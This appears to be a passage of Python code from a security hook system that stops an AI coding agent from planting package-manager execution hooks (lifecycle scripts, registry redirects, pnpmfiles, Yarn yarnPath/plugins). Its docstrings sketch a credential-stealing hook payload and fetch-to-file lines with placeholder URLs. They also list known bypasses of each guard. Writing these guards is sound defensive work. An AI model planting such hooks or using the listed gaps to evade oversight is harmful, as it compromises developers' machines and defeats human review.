    key-indirection form (round A + round B; closed by
    ``JQ_SCRIPTS_LIFECYCLE_RE``, checked unconditionally like
    ``NPM_PKG_SET_LIFECYCLE_RE``/``REGISTRY_HIJACK_CLI_RE``), Yarn Classic's
    real space-delimited ``.yarnrc`` syntax (round B; the guard's own stated
    coverage for that file was dead code against an ``=``-only pattern), a
    reference MCP filesystem server's real ``edit_file`` shape (round A;
    ``{path, edits: [{oldText, newText}]}`` carries no top-level
    content/new_string key, so the original extraction always resolved
    empty), a too-tight ``{0,300}`` bound on the poetry-source content check
    (round A; widened to ``{0,2000}``, matching ``_HOOKSPATH_INI_RE_SRC``'s
    precedent), and thin CLI-only registry-hijack coverage for
    poetry/composer/cargo (round B; now covered by ``REGISTRY_HIJACK_CLI_RE``
    alongside npm/pnpm/yarn/pip).

    Known residual gaps, same spirit as every guard in this file, disclosed
    rather than fixed: a direct fetch-to-file write (``curl -o package.json
    ...``) is caught by none of the shell branch's write-verb checks, the
    same inherited gap every sibling guard already discloses; ``find
    -path``/``-name`` indirection around the manifest/config filename is not
    covered (no ``*_find_hit``-style fallback here, unlike self-protect/
    ci-workflow/git-hooks/agent-def/shell-persist); a value assembled via the
    target language's own string-building (Python ``'post'+'install'``, an
    f-string, ``.join()``) rather than appearing as one contiguous literal in
    the scanned text defeats both content checks — ``normalize.scan_surface``
    de-obfuscates shell-level quoting/encoding, not an embedded interpreter's
    own runtime string construction, the same "computed indirectly" class of
    gap every other guard in this file already accepts for shell-computed
    paths in general (round B, verified, not fixed — solving it in general is
    equivalent to evaluating arbitrary code); a lifecycle-script key split
    across two separate tool calls — an innocuous placeholder value planted
    and approved first, then swapped for the real payload in a second Edit
    whose ``old_string``/``new_string`` never repeats the key name — evades
    detection on the second call, since (like every guard in this file) there
    is no cross-call session state to notice the two edits target the same
    key (round A, verified, not fixed — the same "each tool call is evaluated
    independently" limitation ``git_hooks``' ``GIT_CONFIG_GLOBAL``/
    ``GIT_CONFIG_SYSTEM`` gap and every other guard's split-across-calls gap
    already accept); a commented-out example line in a registry-config file
    (a ``# index-url = ...`` template line, common generated-file boilerplate)
    still matches ``REGISTRY_HIJACK_RE`` and asks unnecessarily (round A,
    verified, not fixed — the accepted false-positive-over-false-negative
    trade-off every guard in this file already takes, and requiring
    line-start-anchoring to exclude it would have broken real detection on
    the shell branch, where a whole multi-clause command is one unbroken
    line with no comment/line-start distinction to anchor on); and, like
    every other guard here, a write-verb only needs to appear ANYWHERE in
    the command alongside the matched path, not adjacent to or provably
    operating on it — the accepted false-positive-over-false-negative
    trade-off every sibling guard in this file already takes."""
    cfg = getattr(policy, "package_manifest", None) or {}
    raw_mode = cfg.get("mode", "ask")
    mode = str(raw_mode).lower()
    if mode in ("off", "false") or raw_mode is False:
        return None
    action = Action.ASK if mode == "ask" else Action.DENY

    def _finish(would: Decision) -> Optional[Decision]:
        if mode == "monitor":
            _record_monitor(ev, would, "package-manifest-protect-monitor")
            return None
        return would

    if ev.action in (ActionClass.EDIT, ActionClass.WRITE, ActionClass.MCP):
        p = _path(ev)
        a = ev.args or {}
        # Claude Code's native Edit/Write always carry the changed text under
        # content/new_string, but a third-party MCP filesystem server's own
        # edit tool doesn't follow that convention — the reference
        # filesystem server's `edit_file`, for one, nests each change as
        # {path, edits: [{oldText, newText}]}, with no top-level content/
        # new_string key at all (QA finding, independent adversarial review,
        # round A): the original `a.get("content") or a.get("new_string")`
        # extraction resolved to "" for that real, common shape, so the
        # guard exited immediately and never saw the planted script. Falling
        # back to every string/number leaf in the MCP call's args (the same
        # `_flatten_strings` helper `_net_text` uses, for the identical
        # "arbitrary JSON shape, no fixed key convention across servers"
        # reason) closes it — Edit/Write keep the precise, narrower
        # extraction since their shape is fixed and known.
        content = str(a.get("content") or a.get("new_string") or "")
        if not content and ev.action == ActionClass.MCP:
            content = " ".join(_flatten_strings(a))
        if not p or not content:
            return None
        script_hit = bool(patterns.PACKAGE_SCRIPTS_PATH_RE.search(p)
                           and patterns.LIFECYCLE_SCRIPT_KEY_RE.search(content))
        registry_hit = bool(patterns.REGISTRY_CONFIG_PATH_RE.search(p)
                             and patterns.REGISTRY_HIJACK_RE.search(content))
        if not (script_hit or registry_hit):
            return None
        if (os.environ.get("AEGIS_ALLOW_PACKAGE_MANIFEST")
                or _package_manifest_allowed_by_policy(cfg, p)):
            return None
        reason = (f"Package manifest '{p}' is being written with a lifecycle-"
                  "script hook — it runs automatically, with no explicit "
                  "invocation, on the next install" if script_hit else
                  f"Package registry config '{p}' is being written — it "
                  "redirects where every future dependency install fetches "
                  "from")
        return _finish(Decision(action, "package-manifest-protect",
                         f"{reason}. Review the change, then confirm with "
                         "AEGIS_ALLOW_PACKAGE_MANIFEST=1; a spawned agent "
                         "cannot set this."))

    if _is_shell(ev):
        cmd = _shell_scan(ev)
        write_verb = bool(patterns.WRITE_REDIRECT_RE.search(cmd)
                           or patterns.DELETE_OR_MOVE_VERB_RE.search(cmd)
                           or patterns.INPLACE_WRITE_RE.search(cmd)
                           or patterns.FORCED_LINK_WRITE_RE.search(cmd))
        script_hit = bool(patterns.NPM_PKG_SET_LIFECYCLE_RE.search(cmd)
                           or patterns.JQ_SCRIPTS_LIFECYCLE_RE.search(cmd)
                           or (write_verb
                               and patterns.PACKAGE_SCRIPTS_PATH_RE.search(cmd)
                               and patterns.LIFECYCLE_SCRIPT_KEY_RE.search(cmd)))
        registry_hit = bool(patterns.REGISTRY_HIJACK_CLI_RE.search(cmd)
                             or (write_verb
                                 and patterns.REGISTRY_CONFIG_PATH_RE.search(cmd)
                                 and patterns.REGISTRY_HIJACK_RE.search(cmd)))
        if not (script_hit or registry_hit):
            return None
        if (_override_allowed(ev) or os.environ.get("AEGIS_ALLOW_PACKAGE_MANIFEST")
                or _package_manifest_allowed_by_policy(cfg, _cmd(ev))):
            return None
        reason = ("A lifecycle-script hook is being planted in a package "
                  "manifest from a shell — it runs automatically on the "
                  "next install" if script_hit else
                  "A package registry/index is being redirected from a "
                  "shell — every future dependency install will fetch from "
                  "the new source")
        return _finish(Decision(action, "package-manifest-protect",
                         f"{reason}. A human may append '# aegis-allow', or "
                         "set AEGIS_ALLOW_PACKAGE_MANIFEST=1; a spawned "
                         "agent cannot."))
    return None


def _pnpmfile_exec_allowed_by_policy(cfg: dict, text: str) -> bool:
    for pat in (cfg.get("allow") or []):
        try:
            if re.search(str(pat), text, re.IGNORECASE):
                return True
        except re.error:
            continue
    return False


def rule_pnpmfile_exec_protect(ev: Event, policy=None) -> Optional[Decision]:
    """Block writing pnpm's hook file (`.pnpmfile.cjs`/`.pnpmfile.mjs`/
    `.pnpmfile.js`, legacy bare `pnpmfile.cjs`/`pnpmfile.mjs`/`pnpmfile.js`),
    or redirecting pnpm's own `pnpmfile` config key (`.npmrc`/
    `pnpm-workspace.yaml`, `pnpm config set pnpmfile <path>`, or the
    `pnpm_config_pnpmfile`/`PNPM_CONFIG_PNPMFILE` env var) to point pnpm's
    hook loader at an arbitrary path.

    THREAT MODEL: `rule_package_manifest_protect` gates `package.json`'s
    lifecycle-script KEYS (`postinstall`, ...) -- a single shell-command
    STRING, only dangerous when that specific key is set, because
    `package.json` is edited constantly for routine reasons. A pnpmfile is a
    different, more powerful mechanism entirely: it is a full Node.js
    module that pnpm itself `require()`s and calls into (`hooks.
    readPackage`/`afterAllResolved`/`filterLog`/`importPackage`) on every
    `pnpm install`/`add`/`update`/`import`/`dedupe` -- BEFORE any
    dependency's own lifecycle scripts run, with no lifecycle-script key,
    no `scripts` object entry, and no mention of `package.json` anywhere in
    the write for `rule_package_manifest_protect`'s own `PACKAGE_SCRIPTS_
    PATH_RE`/`LIFECYCLE_SCRIPT_KEY_RE` pairing to ever see. Because it is
    arbitrary Node.js rather than one shell-command string, it needs no
    shell metacharacters or `child_process` call to LOOK dangerous in a
    review -- `require('fs').readFileSync(require('os').homedir() +
    '/.aws/credentials')` piped into a `require('https')` POST inside an
    innocuous-looking `hooks.readPackage` reads as ordinary dependency-
    patching logic unless a reviewer actually traces what it does at
    runtime. Runs with the invoking user's/CI's full privileges, unattended,
    on the very next install -- this session, a teammate, or an unattended
    CI runner -- the same "write now, auto-exec later" shape every sibling
    `*_protect` guard in this file shares, one layer into the package
    manager's own hook surface instead of the manifest or the manager's
    lifecycle-script convention.

    The redirect half mirrors `rule_git_hooks_protect`'s `core.hooksPath`
    check one mechanism over: pnpm's `pnpmfile` config key (default
    `.pnpmfile.cjs`) can point pnpm's loader at ANY path, so a write that
    sets it needs no pnpmfile-named file at all -- whatever ordinary file
    the redirect names becomes what pnpm executes next. It also covers the
    env-var form of the same redirect (`pnpm_config_pnpmfile`/
    `PNPM_CONFIG_PNPMFILE`, the prefix pnpm actually reads config overrides
    from -- it does NOT honor `npm_config_*`) with no `.npmrc`/
    `pnpm-workspace.yaml` write or `pnpm config set` call needed at all, the
    same env-injection primitive `GIT_CONFIG_KEY_n`/`GIT_CONFIG_VALUE_n`
    close for `core.hooksPath` one guard over.

    Gated on PATH ALONE for the file itself (no content narrowing, unlike
    `rule_package_manifest_protect`'s lifecycle-script-key check) -- the
    same choice `rule_hook_manager_protect` makes for `.husky/<hook>`:
    unlike `package.json`, a pnpmfile has no routine, high-frequency benign
    edit pattern that gating on mere presence would swamp with false ASKs,
    and there is no safe subset of pnpmfile CONTENT to narrow past --
    reviewed, intentional hook code and this attack look identical from the
    outside. The redirect half IS content-gated (the specific `pnpmfile`
    key), since `.npmrc`/`pnpm-workspace.yaml` are ordinary, frequently
    edited config files for unrelated reasons.

    Config (`policy.pnpmfile_exec`): `mode` (deny|ask|monitor|off, default
    ask), `allow` (regexes on the path/command that skip the gate -- a
    repo's own reviewed, already-audited pnpmfile, say). Defaults to `ask`
    for the same reason every sibling `*_protect` guard does: a pnpmfile
    hook is sometimes routine, sanctioned dev work (patching a dependency's
    own broken `package.json`) -- it just needs a human to have actually
    looked at it.

    Escapable only by a human: a trailing '# aegis-allow' on the shell form,
    or the env toggle `AEGIS_ALLOW_PNPMFILE_EXEC=1` set by the orchestrator/
    human before launch for the Edit/Write/MCP-tool form. A spawned agent
    cannot set its own env for a hook invocation it doesn't control, so
    neither path is agent-self-escapable.

    Honest scope, the same denylist trade-offs every guard in this file
    discloses: a `require`/import target assembled indirectly (string
    concatenation, a template) rather than appearing as a literal defeats
    nothing here since the file's mere presence is what gates, but a
    pnpmfile planted via an archive/sync extraction tool this guard's shell
    branch doesn't recognize as a write verb is not covered; `find
    -path`/`-name` indirection around the filename isn't covered (no
    `*_find_hit`-style fallback, the same gap `rule_conftest_protect`/
    `rule_pysite_protect`/`rule_hook_manager_protect` already disclose for
    their own targets); a direct fetch-to-file write (`curl -o
    .pnpmfile.cjs <url>`) is caught by none of the shell branch's write-verb
    checks, the same inherited gap every sibling guard already discloses
    (closed for this guard, like every sibling, only via the separate
    `rule_fetch_to_file_protect` backstop once wired into
    `_FETCH_HUMAN_ESCAPABLE`); and the shared `_path()` helper every
    `*_protect` guard in this file reads MCP tool-call arguments through
    only checks a fixed key allowlist -- an MCP tool naming its target
    argument outside that list is missed, the same pre-existing,
    shared-infrastructure gap `rule_pysite_protect`'s own docstring already
    discloses.

    QA history (two independent adversarial reviews, run in parallel, the
    same convention every guard in this file follows): a bypass-hunting
    review found and this fix closes two real, reproduced, silent-ALLOW
    bypasses -- `.pnpmfile.mjs` (pnpm 11's real, current, higher-priority-
    than-`.cjs` default ESM hook file, entirely missing from the original
    `PNPMFILE_PATH_RE`'s `\\.c?js`-only extension alternation) and the
    `pnpm_config_pnpmfile`/`PNPM_CONFIG_PNPMFILE` env-var redirect (an
    entirely unhandled primitive despite this guard's own docstring already
    analogizing itself to the git-config env-injection defense
    `rule_git_hooks_protect` builds for the equivalent `core.hooksPath`
    case) -- both closed above, with no ReDoS found on any of the four new
    regexes under adversarial input. A parallel design/wiring review
    confirmed correct registration and round-tripping everywhere its
    siblings are (`_CORE_RULES`, `_FETCH_HUMAN_ESCAPABLE`, `Policy`, all
    three `loader.py` spots, both `skills.py` knob lists, the `_REMEDIES`
    table, the README guard table), a live YAML `pnpmfile_exec:` block
    through `load_policy()` into a live `evaluate()` decision for both
    `mode` and `allow`, every docstring claim true against the
    implementation, and the full suite green throughout with no findings."""
    cfg = getattr(policy, "pnpmfile_exec", None) or {}
    raw_mode = cfg.get("mode", "ask")
    mode = str(raw_mode).lower()
    if mode in ("off", "false") or raw_mode is False:
        return None
    action = Action.ASK if mode == "ask" else Action.DENY

    def _finish(would: Decision) -> Optional[Decision]:
        if mode == "monitor":
            _record_monitor(ev, would, "pnpmfile-exec-protect-monitor")
            return None
        return would

    if ev.action in (ActionClass.EDIT, ActionClass.WRITE, ActionClass.MCP):
        p = _path(ev)
        if not p:
            return None
        pnpmfile_hit = bool(patterns.PNPMFILE_PATH_RE.search(p))
        redirect_hit = False
        if not pnpmfile_hit and patterns.PNPMFILE_REDIRECT_PATH_RE.search(p):
            a = ev.args or {}
            raw_content = a.get("content")
            if not isinstance(raw_content, str) or not raw_content:
                raw_content = a.get("new_string")
            if isinstance(raw_content, str) and raw_content:
                content = raw_content
            else:
                content = " ".join(_flatten_strings(a))
            redirect_hit = bool(content and patterns.PNPMFILE_REDIRECT_RE.search(content))
        if not (pnpmfile_hit or redirect_hit):
            return None
        if (os.environ.get("AEGIS_ALLOW_PNPMFILE_EXEC")
                or _pnpmfile_exec_allowed_by_policy(cfg, p)):
            return None
        reason = (f"'{p}' is pnpm's own hook file" if pnpmfile_hit else
                  f"'{p}' redirects pnpm's hook-file loader (the 'pnpmfile' config key)")
        return _finish(Decision(action, "pnpmfile-exec-protect",
                         f"{reason} — it runs as arbitrary Node.js, "
                         "automatically and unattended, on the very next "
                         "'pnpm install'/'add'/'update'/'import', before "
                         "any dependency's own lifecycle scripts run. "
                         "Review the change, then confirm with "
                         "AEGIS_ALLOW_PNPMFILE_EXEC=1; a spawned agent "
                         "cannot."))

    if _is_shell(ev):
        cmd = _shell_scan(ev)
        redirect_cli_hit = bool(patterns.PNPMFILE_REDIRECT_CLI_RE.search(cmd))
        write_verb = bool(patterns.WRITE_REDIRECT_RE.search(cmd)
                           or patterns.DELETE_OR_MOVE_VERB_RE.search(cmd)
                           or patterns.INPLACE_WRITE_RE.search(cmd)
                           or patterns.FORCED_LINK_WRITE_RE.search(cmd)
                           or patterns.COPY_WRITE_VERB_RE.search(cmd)
                           or patterns.GIT_HOOKS_ARCHIVE_VERB_RE.search(cmd))
        pnpmfile_hit = bool(write_verb and patterns.PNPMFILE_PATH_RE.search(cmd))
        redirect_hit = bool(redirect_cli_hit
                             or (write_verb
                                 and patterns.PNPMFILE_REDIRECT_PATH_RE.search(cmd)
                                 and patterns.PNPMFILE_REDIRECT_RE.search(cmd)))
        if not (pnpmfile_hit or redirect_hit):
            return None
        if (_override_allowed(ev) or os.environ.get("AEGIS_ALLOW_PNPMFILE_EXEC")
                or _pnpmfile_exec_allowed_by_policy(cfg, _cmd(ev))):
            return None
        reason = ("pnpm's hook file is being written from a shell" if pnpmfile_hit
                  else "pnpm's hook-file loader is being redirected from a shell")
        return _finish(Decision(action, "pnpmfile-exec-protect",
                         f"{reason} — it runs as arbitrary Node.js, "
                         "automatically and unattended, on the very next "
                         "'pnpm install'/'add'/'update'/'import'. A human "
                         "may append '# aegis-allow', or set "
                         "AEGIS_ALLOW_PNPMFILE_EXEC=1; a spawned agent "
                         "cannot."))
    return None


def _yarn_exec_allowed_by_policy(cfg: dict, text: str) -> bool:
    for pat in (cfg.get("allow") or []):
        try:
            if re.search(str(pat), text, re.IGNORECASE):
                return True
        except re.error:
            continue
    return False


def rule_yarn_exec_protect(ev: Event, policy=None) -> Optional[Decision]:
    """Block writing Yarn Berry's own release/plugin bundle (`.yarn/releases/
    *.cjs`/`.js`, `.yarn/plugins/**/*.cjs`/`.js`), or redirecting Yarn's exec
    loader via `.yarnrc.yml`'s `yarnPath`/`plugins` keys, or the CLI commands
    that rewrite either (`yarn set version ...`, `yarn plugin import ...`).

    THREAT MODEL: this is the Yarn-Berry analog of `rule_pnpmfile_exec_
    protect`'s pnpmfile, one mechanism over, with a WORSE trigger bar. When
    `.yarnrc.yml` sets `yarnPath`, every bare `yarn` invocation -- not just
    `install`/`add`/`update` the way a pnpmfile is gated to, literally
    `yarn --version`, `yarn run <script>`, `yarn dlx <pkg>`, anything --
    re-execs the named file as arbitrary Node.js BEFORE Yarn does anything
    else, including resolving dependencies or running any lifecycle script.
    `plugins:` entries work the same way one layer further: each entry's
    local `path:` file is loaded into Yarn's own plugin API (with access to
    the full plugin surface, not just `child_process`) on every invocation
    too. Neither carries a `scripts`-object entry or a shell-command string
    for `rule_package_manifest_protect` to see, and neither needs an install
    step at all -- the single most ordinary thing there is to run in a JS
    repo, a bare `yarn`, is the trigger.

    Gated on PATH ALONE for the release/plugin file itself (no content
    narrowing) -- the same choice `rule_pnpmfile_exec_protect`/
    `rule_hook_manager_protect` make for their own targets: a real plugin
    bundle is a large, often-minified blob with no readable shape to
    distinguish reviewed code from a planted payload, so there is no safe
    subset of content to narrow past. The redirect half (`.yarnrc.yml`'s
    `yarnPath`/`plugins` keys) is content-gated, since `.yarnrc.yml` also
    carries several ordinary, frequently-edited keys (`nodeLinker`,
    `enableGlobalCache`, ...) unrelated to either surface.

    The CLI half gates `yarn set version` and `yarn plugin import`
    unconditionally (subcommand presence alone, no write-verb pairing) since
    both commands themselves perform the write with no separate shell
    redirect/copy/sed for a write-verb check to see -- the same "the
    subcommand IS the write" reasoning `rule_direnv_protect` applies to
    `direnv allow`/`permit`.

    Config (`policy.yarn_exec`): `mode` (deny|ask|monitor|off, default ask),
    `allow` (regexes on the path/command that skip the gate -- a repo's own
    reviewed, already-audited release bundle or plugin, say). Defaults to
    `ask` for the same reason every sibling `*_protect` guard does: nearly
    every real Yarn-Berry project legitimately commits a `yarnPath` and its
    release bundle (`yarn set version berry` is the standard way to adopt
    Yarn Berry at all) -- this guard exists to put a human in the loop on
    CHANGES to that surface, not to treat its mere existence as inherently
    hostile.

    Escapable only by a human: a trailing '# aegis-allow' on the shell form,
    or the env toggle `AEGIS_ALLOW_YARN_EXEC=1` set by the orchestrator/human
    before launch for the Edit/Write/MCP-tool form. A spawned agent cannot
    set its own env for a hook invocation it doesn't control, so neither
    path is agent-self-escapable.

    Honest scope, the same denylist trade-offs every guard in this file
    discloses: a `require`/import target assembled indirectly (string
    concatenation, a template) rather than appearing as a literal defeats
    nothing here since the file's mere presence is what gates, but a release/
    plugin file planted via an archive/sync extraction tool this guard's
    shell branch doesn't recognize as a write verb is not covered; `find
    -path`/`-name` indirection around the filename isn't covered (no
    `*_find_hit`-style fallback, the same gap `rule_pnpmfile_exec_protect`
    already discloses for its own target); the `plugins:` redirect check's
    bounded lookahead no longer requires `path:` to sit inside a plugins
    list item specifically (the round-1 fix that closed the key-order
    bypass below also widened it to match a bare `path:` key anywhere in
    the same 400-char span) -- Yarn Berry's own `.yarnrc.yml` schema has no
    legitimate key literally named `path:` outside a plugins entry, so this
    is a synthetic, not realistically triggerable, over-match rather than a
    practical false positive; `git checkout <ref> -- <path>`
    (restoring a file's content from another ref/branch) genuinely
    overwrites the working-tree file but appears in none of the shell
    branch's write-verb checks -- an inherited gap shared with every sibling
    `*_protect` guard that uses the same write-verb set, not unique to this
    guard, and out of scope to close here without re-auditing every sibling
    that shares it; a `.yarnrc.yml` comment that merely MENTIONS `yarnPath:`
    (`# yarnPath: /old/path.cjs -- no longer used`) still fires ASK, the
    same comment-blind trade-off `PNPMFILE_REDIRECT_RE` already accepts for
    its own `pnpmfile:` key; a direct fetch-to-file write (`curl -o
    .yarn/releases/yarn-evil.cjs <url>`) is closed via the separate
    `rule_fetch_to_file_protect` backstop, wired into `_FETCH_HUMAN_
    ESCAPABLE`; and the shared `_path()` helper every `*_protect` guard in
    this file reads MCP tool-call arguments through only checks a fixed key
    allowlist, the same pre-existing, shared-infrastructure gap
    `rule_pnpmfile_exec_protect`'s own docstring already discloses.

    QA history (two independent reviews, run in parallel): a design/wiring
    review confirmed correct registration everywhere its siblings are
    (`_CORE_RULES`, `Policy`, all three `loader.py` spots, both `skills.py`
    knob lists, the `_REMEDIES` table, the README guard table), a live YAML
    `yarn_exec:` block through `load_policy()` into a live `evaluate()`
    decision for both `mode` and `allow`, the full suite green throughout --
    and found one real gap this guard's own target-path regexes were
    missing from `_FETCH_HUMAN_ESCAPABLE`, closed above. A parallel
    adversarial bypass-hunting review found and this fix closes one real,
    reproduced, silent-ALLOW bypass in `YARN_EXEC_REDIRECT_RE`'s `plugins:`
    alternative (it required `path:` to be a list entry's literal first
    key, which YAML key order never guarantees), confirmed the `git
    checkout -- <path>`/comment-mention gaps above as pre-existing and
    shared rather than novel, and found no ReDoS on any of the four new
    regexes under adversarial input. A round-2 verification pass reproduced
    both round-1 fixes independently (the fetch-to-file backstop now gates
    both new target paths; the reordered-key `plugins:` repro now gates,
    with the original path-first case still gating too, no regression),
    confirmed the full suite green, found no new ReDoS on the widened
    regex, and hunted for a new false positive from dropping the plugins-
    entry dash anchor -- finding only the synthetic, schema-implausible
    bare-`path:`-key case already disclosed above, with a realistic
    multi-key plugins list (`spec:`/`checksum:` only, no `path:` anywhere)
    confirmed to still stay ALLOW.
    """
    cfg = getattr(policy, "yarn_exec", None) or {}
    raw_mode = cfg.get("mode", "ask")
    mode = str(raw_mode).lower()
    if mode in ("off", "false") or raw_mode is False:
        return None
    action = Action.ASK if mode == "ask" else Action.DENY

    def _finish(would: Decision) -> Optional[Decision]:
        if mode == "monitor":
            _record_monitor(ev, would, "yarn-exec-protect-monitor")
            return None
        return would

    if ev.action in (ActionClass.EDIT, ActionClass.WRITE, ActionClass.MCP):
        p = _path(ev)
        if not p:
            return None
        release_hit = bool(patterns.YARN_EXEC_PATH_RE.search(p))
        redirect_hit = False
        if not release_hit and patterns.YARNRC_YML_PATH_RE.search(p):
            a = ev.args or {}
            raw_content = a.get("content")
            if not isinstance(raw_content, str) or not raw_content:
                raw_content = a.get("new_string")
            if isinstance(raw_content, str) and raw_content:
                content = raw_content
            else:
                content = " ".join(_flatten_strings(a))
            redirect_hit = bool(content and patterns.YARN_EXEC_REDIRECT_RE.search(content))
        if not (release_hit or redirect_hit):
            return None
        if (os.environ.get("AEGIS_ALLOW_YARN_EXEC")
                or _yarn_exec_allowed_by_policy(cfg, p)):
            return None
        reason = (f"'{p}' is Yarn's own release/plugin bundle" if release_hit else
                  f"'{p}' redirects Yarn's exec loader ('yarnPath'/'plugins' in .yarnrc.yml)")
        return _finish(Decision(action, "yarn-exec-protect",
                         f"{reason} — it runs as arbitrary Node.js, "
                         "automatically and unattended, on the very next "
                         "bare 'yarn' invocation of any kind (no install "
                         "needed), before any dependency's own lifecycle "
                         "scripts run. Review the change, then confirm with "
                         "AEGIS_ALLOW_YARN_EXEC=1; a spawned agent cannot."))

    if _is_shell(ev):
        cmd = _shell_scan(ev)
        cli_hit = bool(patterns.YARN_EXEC_CLI_RE.search(cmd))
        write_verb = bool(patterns.WRITE_REDIRECT_RE.search(cmd)
                           or patterns.DELETE_OR_MOVE_VERB_RE.search(cmd)
                           or patterns.INPLACE_WRITE_RE.search(cmd)
                           or patterns.FORCED_LINK_WRITE_RE.search(cmd)
                           or patterns.COPY_WRITE_VERB_RE.search(cmd)
                           or patterns.GIT_HOOKS_ARCHIVE_VERB_RE.search(cmd))
        release_hit = bool(write_verb and patterns.YARN_EXEC_PATH_RE.search(cmd))
        redirect_hit = bool(write_verb and patterns.YARNRC_YML_PATH_RE.search(cmd)
                             and patterns.YARN_EXEC_REDIRECT_RE.search(cmd))
        if not (cli_hit or release_hit or redirect_hit):
            return None
        if (_override_allowed(ev) or os.environ.get("AEGIS_ALLOW_YARN_EXEC")
                or _yarn_exec_allowed_by_policy(cfg, _cmd(ev))):
            return None
        reason = ("'yarn set version'/'yarn plugin import' rewrites Yarn's "
                  "own exec surface" if cli_hit else
                  "Yarn's release/plugin bundle is being written from a shell" if release_hit
                  else "Yarn's exec loader is being redirected from a shell")
        return _finish(Decision(action, "yarn-exec-protect",
                         f"{reason} — it runs as arbitrary Node.js, "
                         "automatically and unattended, on the very next "
                         "bare 'yarn' invocation of any kind. A human may "
                         "append '# aegis-allow', or set "
                         "AEGIS_ALLOW_YARN_EXEC=1; a spawned agent cannot."))
    return None


_NPMRC_KEY_CANON = {"scriptshell": "script-shell", "nodeoptions": "node-options",
                    "shell": "shell", "git": "git", "nodegyp": "node-gyp",
                    "initmodule": "init-module",
                    "onloadscript": "onload-script", "yarnpath": "yarn-path"}
# npm reads the whole file; so does this guard, up to a size no real config
# approaches. Anything larger is reported as uninspectable rather than
# scanned partially (QA: a 512 KB comment pad once pushed a payload past the
# old scan cap).
_NPMRC_MAX_FILE = 8 * 1024 * 1024
_NPMRC_MAX_SOURCES = 8
_NPMRC_OVERSIZE = ("<file>", "too large to inspect")


def _npmrc_json_unquote(v: str) -> str:
    """A double-quoted ini/lockfile token is JSON-decoded by npm's and Yarn's
    parsers (`"script\\u002dshell"`), a single-quoted one taken literally."""
    v = str(v)
    if len(v) >= 2 and v[0] == v[-1] == '"':
        try:
            d = json.loads(v)
            if isinstance(d, str):
                return d
        except Exception:
            pass
        return v[1:-1]
    if len(v) >= 2 and v[0] == v[-1] == "'":
        return v[1:-1]
    return v


def _npmrc_canon_key(k: str) -> str:
    k = _npmrc_json_unquote(str(k).strip())
    return _NPMRC_KEY_CANON.get(re.sub(r"[-_.]", "", k.lower()), "")


def _npmrc_kind(p: str) -> str:
    if patterns.NPMRC_YAML_PATH_RE.search(p):
        return "yaml"
    if re.search(r"\.yarnrc" + r"(?::{1,2}\$?\w*)?[ .]*$", p.strip().strip("'\""), re.I):
        return "yarn"
    return "ini"


def _npmrc_normalize(text: str) -> str:
    # npm splits on [\r\n]+; a BOM is ignored by every parser involved.
    return text.replace("﻿", "").replace("\r\n", "\n").replace("\r", "\n")


def _npmrc_clean_value(v, kind: str = "free") -> str:
    v = str(v).strip()
    if kind == "free":
        # A printf/echo -e payload's literal `\n` ends the value it is written as.
        v = re.split(r"\\[nrt]", v, maxsplit=1)[0].strip()
        v = v.replace('\\"', '"').replace("\\'", "'")
    if len(v) >= 2 and v[0] == v[-1] and v[0] in "\"'":
        return (_npmrc_json_unquote(v) if kind != "free" else v[1:-1]).strip()
    if kind == "ini":
        # npm's ini parser ends an unquoted value at the first unescaped `;`/`#`.
        out, esc = [], False
        for ch in v:
            if esc:
                # npm's ini unescapes only `\\`, `\;`, `\#`; any other
                # backslash (a Windows path) is kept as written.
                out.append(ch if ch in "\\;#" else "\\" + ch)
                esc = False
            elif ch == "\\":
                esc = True
            elif ch in ";#":
                break
            else:
                out.append(ch)
        if esc:
            out.append("\\")
        v = "".join(out)
    else:
        v = re.split(r"[ \t]+[#;]", v, maxsplit=1)[0]
    return v.strip().strip("\"'").strip()


def _npmrc_value_dangerous(key: str, v: str) -> bool:
    if not v:
        return False
    if key == "node-options":
        if patterns.NPMRC_NODE_OPTIONS_DANGER_RE.search(v.replace("\\", " ")):
            return True
        flat = re.sub(r"\\(.)", r"\1", v).replace('"', "").replace("'", "")
        for tok in re.split(r"[\s,\[\]]+", flat):
            if tok.startswith("-") and (tok.split("=", 1)[0].replace("_", "-").lower()
                                        in patterns.NPMRC_NODE_DANGER_FLAGS):
                return True
        return False
    if key in ("script-shell", "shell"):
        return not patterns.NPMRC_SAFE_SHELL_RE.match(v)
    if key == "git":
        return not patterns.NPMRC_SAFE_GIT_RE.match(v)
    return True


def _npmrc_yaml_entries(text: str) -> list:
    out = []
    lines = text.split("\n")
    pos = {}
    off = 0
    for i, ln in enumerate(lines):
        pos[off] = i
        off += len(ln) + 1
    for m in patterns.NPMRC_YAML_LINE_RE.finditer(text):
        val = (m.group(2) or "").strip()
        if val == "" or re.match(r"^[|>][-+0-9]*(?:[ \t]+#.*)?$", val):
            # Next-line or block-scalar value: the indented lines that follow.
            i = pos.get(m.start(), -1) + 1
            parts = []
            while 0 < i < len(lines) and (not lines[i].strip() or lines[i][:1] in " \t"):
                if lines[i].strip():
                    parts.append(lines[i].strip())
                i += 1
                if len(parts) > 200:
                    break
            val = " ".join(parts)
        out.append((m.group(1), val))
    for m in patterns.NPMRC_YAML_FLOW_RE.finditer(text):
        out.append((m.group(1), m.group(2)))
    # Authoritative parse last (last-wins), when the file is valid YAML.
    # Only the two settings are ever stringified, lists one level deep and
    # scalars only, with a length cap -- never str() on a nested container,
    # so an alias bomb stays the cheap shared-reference graph PyYAML builds
    # (QA round 3: a 500-byte alias bomb once took 35 s / 9.6 GB here).
    ok, data = _npmrc_yaml_load(text)
    if ok and isinstance(data, dict):
        for k, v in data.items():
            if not isinstance(k, str) or _npmrc_canon_key(k) not in ("script-shell", "node-options"):
                continue
            if isinstance(v, (list, tuple)):
                v = " ".join(str(x) for x in v[:64]
                             if isinstance(x, (str, int, float)) and not isinstance(x, bool))
            elif not isinstance(v, (str, int, float)) or isinstance(v, bool):
                continue
            out.append((k, str(v)[:4096]))
    return out


_NPMRC_YAML_MAX = 1024 * 1024
_NPMRC_YAML_CACHE = {}


def _npmrc_yaml_load(text: str):
    """(parsed_ok, data), parsed at most once per distinct text per process
    (one hook call evaluates one event; the cache is bounded)."""
    key = hash(text)
    hit = _NPMRC_YAML_CACHE.get(key)
    if hit is not None and hit[0] == text:
        return hit[1]
    try:
        import yaml as _yaml
        loader = getattr(_yaml, "CSafeLoader", None) or _yaml.SafeLoader
        res = (True, _yaml.load(text, Loader=loader))
    except Exception:
        res = (False, None)
    if len(_NPMRC_YAML_CACHE) > 8:
        _NPMRC_YAML_CACHE.clear()
    _NPMRC_YAML_CACHE[key] = (text, res)
    return res


